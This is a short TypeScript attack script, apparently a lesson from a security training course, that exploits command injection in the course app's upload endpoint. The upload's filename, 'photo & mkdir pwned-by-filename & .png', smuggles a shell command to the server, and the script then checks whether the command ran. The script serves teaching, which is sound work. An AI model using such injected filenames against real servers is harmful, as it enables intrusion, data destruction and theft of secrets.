// Day 6 · Break it: a filename that runs a command on the server.
// Usage: npm run attack:day06-command-injection
// "&" separates commands in both Windows (cmd.exe) and macOS/Linux (sh), so the same name works everywhere.
import fs from "fs";
import { start } from "./lib";
import { loginAs, request } from "../checks/lib/http";

async function main() {
  start("Day 6 · Command injection through an upload's filename");
  fs.rmSync("pwned-by-filename", { recursive: true, force: true });
  const seller = await loginAs("seller");
  const filename = "photo & mkdir pwned-by-filename & .png";
  const form = new FormData();
  form.append("file", new Blob([new Uint8Array([137, 80, 78, 71])], { type: "image/png" }), filename);
  const reply = await request("/api/uploads", { method: "POST", body: form, session: seller });
  console.log(`Uploaded a file named "${filename}" → status ${reply.status}`);
  await new Promise((r) => setTimeout(r, 1500));
  if (fs.existsSync("pwned-by-filename")) {
    console.log("The server ran our command: a folder called pwned-by-filename now exists in the project.");
    console.log("It could just as easily have deleted files or sent your .env.local somewhere.");
    fs.rmSync("pwned-by-filename", { recursive: true, force: true });
  } else {
    console.log("No folder appeared: the command did not run.");
  }
  process.exit(0);
}

main();
